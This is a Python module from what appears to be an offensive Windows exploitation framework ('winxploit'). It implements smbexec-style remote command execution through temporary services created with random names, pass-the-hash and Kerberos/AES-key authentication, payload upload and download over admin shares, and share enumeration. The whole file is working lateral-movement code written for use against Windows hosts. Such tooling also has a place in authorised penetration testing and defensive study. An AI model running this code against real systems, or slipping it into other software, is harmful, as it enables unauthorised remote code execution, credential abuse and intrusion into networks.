"""
winxploit.transport.smb - SMB transport (Impacket)
===================================================

Concrete transport implementation using Impacket's SMBConnection for
authentication, command execution (smbexec-style service creation),
file upload/download via SMB shares, and share enumeration.

Supports password, NTLM-hash, Kerberos, and AES-key authentication.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import asyncio
import builtins
import contextlib
import logging
import os
import random
import string
import tempfile
import time
from typing import Any

from winxploit.transport.base import (
    AuthenticationError,
    AuthMethod,
    BaseTransport,
    CommandExecutionError,
    CommandResult,
    ConnectionError,
    Credential,
    FileTransferError,
    TimeoutError,
    TransportCapability,
    TransportConfig,
    TransportProtocol,
    parse_exit_code_marker,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Conditional Impacket imports
# ---------------------------------------------------------------------------

try:
    from impacket import smb as impacket_smb  # noqa: F401 – used for constants
    from impacket.dcerpc.v5 import scmr
    from impacket.dcerpc.v5 import transport as dcerpc_transport
    from impacket.smbconnection import SMBConnection

    _HAS_IMPACKET = True
except ImportError:
    _HAS_IMPACKET = False


def _require_impacket() -> None:
    """Raise a clear error if Impacket is not installed."""
    if not _HAS_IMPACKET:
        raise ImportError(
            "The 'impacket' library is required for the SMB transport.  "
            "Install it with:  pip install impacket"
        )


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _random_service_name(length: int = 8) -> str:
    """Generate a pseudo-random Windows service name."""
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=length))


def _parse_lm_nt(ntlm_hash: str) -> tuple[str, str]:
    """Split an ``LM:NT`` hash string.  Accepts ``NT`` alone too."""
    if ":" in ntlm_hash:
        lm, nt = ntlm_hash.split(":", 1)
        return lm, nt
    # Only NT hash provided - fabricate empty LM
    return "aad3b435b51404eeaad3b435b51404ee", ntlm_hash


def _build_service_command(command: str, output_filename: str) -> str:
    """Build the smbexec service binPath that runs *command* and captures its
    real exit code.

    ``/V:ON`` enables delayed expansion so ``!ERRORLEVEL!`` reflects the value
    *after* *command* runs.  *command* is NOT wrapped in outer quotes: ``/c``
    consumes the whole remainder of the line, so the trailing ``& echo`` still
    runs, and a *command* that itself contains a double-quote
    (e.g. ``reg query "HKLM\\..."``) is not broken by an enclosing quote.
    """
    out = f"%SystemRoot%\\Temp\\{output_filename}"
    return (
        f"%COMSPEC% /Q /V:ON /c {command} > {out} 2>&1 & "
        f"echo __WX_RC__!ERRORLEVEL!>> {out}"
    )


# ---------------------------------------------------------------------------
# SMB Transport
# ---------------------------------------------------------------------------

class SmbTransport(BaseTransport):
    """SMB transport backed by Impacket's ``SMBConnection``.

    Command execution uses the classic *smbexec* technique: a temporary
    Windows service is created on the remote host via the SCM RPC
    interface.  The service command writes output to a temp file on the
    ``ADMIN$`` share, which is then read back over SMB.

    File upload and download operate over the ``C$`` or ``ADMIN$``
    administrative shares.
    """

    protocol: TransportProtocol = TransportProtocol.SMB

    capabilities: frozenset[TransportCapability] = frozenset({
        TransportCapability.EXECUTE_CMD,
        TransportCapability.EXECUTE_PS,
        TransportCapability.FILE_UPLOAD,
        TransportCapability.FILE_DOWNLOAD,
        TransportCapability.SHARE_ENUM,
    })

    # Share used for output retrieval.
    _OUTPUT_SHARE: str = "C$"
    _OUTPUT_DIR: str = "\\Windows\\Temp\\"

    def __init__(self) -> None:
        _require_impacket()
        super().__init__()

        self._smb_conn: SMBConnection | None = None
        self._scm_rpc: Any | None = None
        self._scm_handle: Any | None = None

    # ------------------------------------------------------------------
    # Connection lifecycle
    # ------------------------------------------------------------------

    async def connect(
        self,
        config: TransportConfig,
        credential: Credential,
    ) -> bool:
        """Establish an SMB session with the remote host."""
        self._config = config
        self._credential = credential

        port = config.port or 445
        host = config.host

        loop = asyncio.get_running_loop()

        try:
            self._smb_conn = await loop.run_in_executor(
                None,
                self._create_smb_connection,
                host,
                port,
                config.timeout,
            )
            await loop.run_in_executor(None, self._authenticate, credential)
            self._connected = True
            logger.info("SMB connection established to %s:%d as %s", host, port, credential.display_name)
            return True

        except Exception as exc:
            self._connected = False
            err_msg = str(exc).lower()
            if "logon_failure" in err_msg or "status_logon_failure" in err_msg:
                raise AuthenticationError(
                    f"SMB authentication failed for {credential.display_name}@{host}: {exc}",
                    protocol=TransportProtocol.SMB,
                ) from exc
            if "access_denied" in err_msg or "status_access_denied" in err_msg:
                raise AuthenticationError(
                    f"SMB access denied for {credential.display_name}@{host}: {exc}",
                    protocol=TransportProtocol.SMB,
                ) from exc
            raise ConnectionError(
                f"SMB connection to {host}:{port} failed: {exc}",
                protocol=TransportProtocol.SMB,
            ) from exc

    async def disconnect(self) -> None:
        """Close the SMB session and any open SCM handles."""
        loop = asyncio.get_running_loop()
        await loop.run_in_executor(None, self._disconnect_sync)
        self._connected = False
        logger.info("SMB connection closed.")

    # ------------------------------------------------------------------
    # Command execution (smbexec style)
    # ------------------------------------------------------------------

    async def execute(self, command: str, *, timeout: int = 30) -> CommandResult:
        """Execute *command* on the remote host via smbexec-style service creation.

        Steps:
        1.  Connect to the SCM (``svcctl``) via DCE/RPC if not already.
        2.  Create a temporary service whose binary path is
            ``cmd.exe /c <command> > <outfile> 2>&1``.
        3.  Start the service, which runs the command.
        4.  Read the output file from the ``ADMIN$`` share.
        5.  Delete the service and the output file.
        """
        self._ensure_connected()
        assert self._smb_conn is not None
        assert self._config is not None

        loop = asyncio.get_running_loop()
        start = time.monotonic()

        try:
            stdout = await asyncio.wait_for(
                loop.run_in_executor(None, self._smbexec, command),
                timeout=timeout,
            )
        except builtins.TimeoutError as exc:
            raise TimeoutError(
                f"SMB command timed out after {timeout}s: {command!r}",
                protocol=TransportProtocol.SMB,
            ) from exc
        except Exception as exc:
            raise CommandExecutionError(
                f"SMB command execution failed: {exc}",
                protocol=TransportProtocol.SMB,
            ) from exc

        elapsed = time.monotonic() - start

        # Extract the real exit code from the __WX_RC__ marker appended by
        # _smbexec.  Falls back to 0 (preserving pre-marker behaviour) when
        # the marker is absent — e.g. older deployments or targets where
        # delayed expansion is disabled.
        code, clean = parse_exit_code_marker(stdout)
        return CommandResult(
            stdout=clean,
            stderr="",
            return_code=code if code is not None else 0,
            execution_time=elapsed,
            transport_protocol=TransportProtocol.SMB,
        )

    # ------------------------------------------------------------------
    # File transfer
    # ------------------------------------------------------------------

    async def upload(self, local_path: str, remote_path: str) -> bool:
        """Upload *local_path* to *remote_path* on the target over SMB.

        *remote_path* must be a full Windows path (e.g.
        ``C:\\Windows\\Temp\\payload.exe``).  The method automatically
        selects the correct share and relative path.
        """
        self._ensure_connected()
        assert self._smb_conn is not None

        if not os.path.isfile(local_path):
            raise FileTransferError(
                f"Local file not found: {local_path}",
                protocol=TransportProtocol.SMB,
            )

        share, path = self._split_unc(remote_path)
        loop = asyncio.get_running_loop()

        try:
            await loop.run_in_executor(
                None,
                self._upload_sync,
                share,
                path,
                local_path,
            )
            logger.info("Uploaded %s -> %s (share=%s)", local_path, remote_path, share)
            return True
        except Exception as exc:
            raise FileTransferError(
                f"SMB upload failed ({local_path} -> {remote_path}): {exc}",
                protocol=TransportProtocol.SMB,
            ) from exc

    async def download(self, remote_path: str, local_path: str) -> bool:
        """Download *remote_path* from the target to *local_path*.

        *remote_path* must be a full Windows path.
        """
        self._ensure_connected()
        assert self._smb_conn is not None

        share, path = self._split_unc(remote_path)
        loop = asyncio.get_running_loop()

        try:
            await loop.run_in_executor(
                None,
                self._download_sync,
                share,
                path,
                local_path,
            )
            logger.info("Downloaded %s -> %s (share=%s)", remote_path, local_path, share)
            return True
        except Exception as exc:
            raise FileTransferError(
                f"SMB download failed ({remote_path} -> {local_path}): {exc}",
                protocol=TransportProtocol.SMB,
            ) from exc

    # ------------------------------------------------------------------
    # Share enumeration
    # ------------------------------------------------------------------

    async def enumerate_shares(self) -> list[dict[str, Any]]:
        """Return a list of SMB shares exposed by the target.

        Each element is a dict with keys ``name``, ``type``, and
        ``remark``.
        """
        self._ensure_connected()
        assert self._smb_conn is not None

        loop = asyncio.get_running_loop()
        raw = await loop.run_in_executor(None, self._smb_conn.listShares)

        shares: list[dict[str, Any]] = []
        for share in raw:
            name: str = share["shi1_netname"][:-1]  # strip null-terminator
            remark: str = share["shi1_remark"][:-1]
            share_type: int = share["shi1_type"]
            shares.append({"name": name, "type": share_type, "remark": remark})

        return shares

    # ------------------------------------------------------------------
    # Liveness check
    # ------------------------------------------------------------------

    async def is_alive(self) -> bool:
        """Check whether the SMB session is still usable."""
        if not self._connected or self._smb_conn is None:
            return False

        loop = asyncio.get_running_loop()
        try:
            # A lightweight operation that exercises the connection.
            await loop.run_in_executor(None, self._smb_conn.listShares)
            return True
        except Exception:
            self._connected = False
            return False

    # ==================================================================
    # Private / synchronous helpers (run via executor)
    # ==================================================================

    def _create_smb_connection(
        self,
        host: str,
        port: int,
        timeout: int,
    ) -> SMBConnection:
        """Create (but do NOT authenticate) an ``SMBConnection``."""
        return SMBConnection(host, host, sess_port=port, timeout=timeout)

    def _authenticate(self, cred: Credential) -> None:
        """Perform authentication on an open ``SMBConnection``."""
        assert self._smb_conn is not None

        method = cred.auth_method

        if method == AuthMethod.KERBEROS:
            self._smb_conn.kerberosLogin(
                cred.username,
                cred.password,
                cred.domain,
                lmhash="",
                nthash="",
                aesKey=cred.aes_key or "",
                kdcHost=None,
                TGT=None,
                TGS=None,
            )
        elif method == AuthMethod.NTLM_HASH:
            lm, nt = _parse_lm_nt(cred.ntlm_hash)
            self._smb_conn.login(
                cred.username,
                "",
                cred.domain,
                lmhash=lm,
                nthash=nt,
            )
        else:
            # Password authentication
            self._smb_conn.login(
                cred.username,
                cred.password,
                cred.domain,
            )

    def _disconnect_sync(self) -> None:
        """Synchronously tear down SCM handles and SMB connection."""
        if self._scm_handle is not None and self._scm_rpc is not None:
            with contextlib.suppress(Exception):
                scmr.hRCloseServiceHandle(self._scm_rpc, self._scm_handle)
            self._scm_handle = None

        if self._scm_rpc is not None:
            with contextlib.suppress(Exception):
                self._scm_rpc.disconnect()
            self._scm_rpc = None

        if self._smb_conn is not None:
            with contextlib.suppress(Exception):
                self._smb_conn.close()
            self._smb_conn = None

    # ------------------------------------------------------------------
    # SCM helpers
    # ------------------------------------------------------------------

    def _get_scm(self) -> tuple[Any, Any]:
        """Return (rpc, scm_handle), creating them if necessary."""
        assert self._smb_conn is not None
        assert self._config is not None

        if self._scm_rpc is not None and self._scm_handle is not None:
            return self._scm_rpc, self._scm_handle

        host = self._config.host
        port = self._config.port or 445

        # Build the RPC transport string.
        string_binding = rf"ncacn_np:{host}[\pipe\svcctl]"
        rpc_transport = dcerpc_transport.DCERPCTransportFactory(string_binding)
        rpc_transport.set_smb_connection(self._smb_conn)
        rpc_transport.setRemoteHost(host)
        rpc_transport.set_dport(port)

        dce = rpc_transport.get_dce_rpc()
        dce.connect()
        dce.bind(scmr.MSRPC_UUID_SCMR)

        resp = scmr.hROpenSCManagerW(dce)
        sc_handle = resp["lpScHandle"]

        self._scm_rpc = dce
        self._scm_handle = sc_handle
        return dce, sc_handle

    def _smbexec(self, command: str) -> str:
        """Execute *command* via service creation and return stdout."""
        assert self._smb_conn is not None

        dce, sc_handle = self._get_scm()

        # Unique file / service names to avoid collisions.
        output_filename = _random_service_name(8) + ".tmp"
        service_name = _random_service_name(8)

        # Full path on the remote FS where output is written.

        # Build the service binPath (see _build_service_command): runs the
        # command, redirects output, and appends a __WX_RC__<code> marker so
        # execute() can report the real exit code. Validate the marker on a
        # live target before relying on exit codes in production engagements.
        bin_path = _build_service_command(command, output_filename)

        try:
            # 1. Create the service.
            resp = scmr.hRCreateServiceW(
                dce,
                sc_handle,
                service_name,
                service_name,
                lpBinaryPathName=bin_path,
                dwStartType=scmr.SERVICE_DEMAND_START,
            )
            svc_handle = resp["lpServiceHandle"]

            # 2. Start the service (the command runs and exits immediately).
            try:
                scmr.hRStartServiceW(dce, svc_handle)
            except Exception:
                # The service will exit with an error code because cmd.exe
                # is not a real service, but the command still ran.
                pass

            # 3. Delete the service.
            with contextlib.suppress(Exception):
                scmr.hRDeleteService(dce, svc_handle)
            with contextlib.suppress(Exception):
                scmr.hRCloseServiceHandle(dce, svc_handle)

            # 4. Read the output file from the share.
            output = self._read_output_file(output_filename)

            return output

        except Exception:
            # Attempt to clean up the service if something went wrong.
            try:
                resp2 = scmr.hROpenServiceW(dce, sc_handle, service_name)
                scmr.hRDeleteService(dce, resp2["lpServiceHandle"])
                scmr.hRCloseServiceHandle(dce, resp2["lpServiceHandle"])
            except Exception:
                pass
            raise

    def _read_output_file(self, filename: str, retries: int = 5) -> str:
        """Read the command output file from the target and delete it."""
        assert self._smb_conn is not None

        share = self._OUTPUT_SHARE
        path = f"\\Windows\\Temp\\{filename}"

        output = b""

        for attempt in range(retries):
            try:
                with tempfile.NamedTemporaryFile(delete=False) as tmp:
                    tmp_path = tmp.name

                # Callback writes chunks into a byte buffer instead.
                buf = bytearray()

                def _store(data: bytes) -> None:
                    buf.extend(data)

                self._smb_conn.getFile(share, path, _store)
                output = bytes(buf)
                break
            except Exception:
                if attempt < retries - 1:
                    time.sleep(0.5)
                else:
                    # Could not read – return empty.
                    return ""

        # Delete the temp output file from the target.
        with contextlib.suppress(Exception):
            self._smb_conn.deleteFile(share, path)

        # Clean up local temp file if created.
        with contextlib.suppress(Exception):
            os.unlink(tmp_path)

        return output.decode("utf-8", errors="replace").strip()

    # ------------------------------------------------------------------
    # File-transfer helpers
    # ------------------------------------------------------------------

    @staticmethod
    def _split_unc(windows_path: str) -> tuple[str, str]:
        """Convert ``C:\\Windows\\Temp\\foo`` -> ``("C$", "\\Windows\\Temp\\foo")``."""
        # Normalise forward slashes.
        windows_path = windows_path.replace("/", "\\")

        if len(windows_path) >= 2 and windows_path[1] == ":":
            drive_letter = windows_path[0].upper()
            remainder = windows_path[2:]  # e.g. \\Windows\\Temp\\foo
            return f"{drive_letter}$", remainder

        # Fallback: assume it is already a relative share path.
        return "C$", windows_path

    def _upload_sync(self, share: str, remote_path: str, local_path: str) -> None:
        """Upload *local_path* to *share*/*remote_path*."""
        assert self._smb_conn is not None
        with open(local_path, "rb") as fh:
            self._smb_conn.putFile(share, remote_path, fh.read)

    def _download_sync(self, share: str, remote_path: str, local_path: str) -> None:
        """Download *share*/*remote_path* to *local_path*."""
        assert self._smb_conn is not None
        with open(local_path, "wb") as fh:
            self._smb_conn.getFile(share, remote_path, fh.write)

    # ------------------------------------------------------------------
    # Guards
    # ------------------------------------------------------------------

    def _ensure_connected(self) -> None:
        """Raise if the transport is not in a connected state."""
        if not self._connected or self._smb_conn is None:
            raise ConnectionError(
                "SMB transport is not connected.  Call connect() first.",
                protocol=TransportProtocol.SMB,
            )
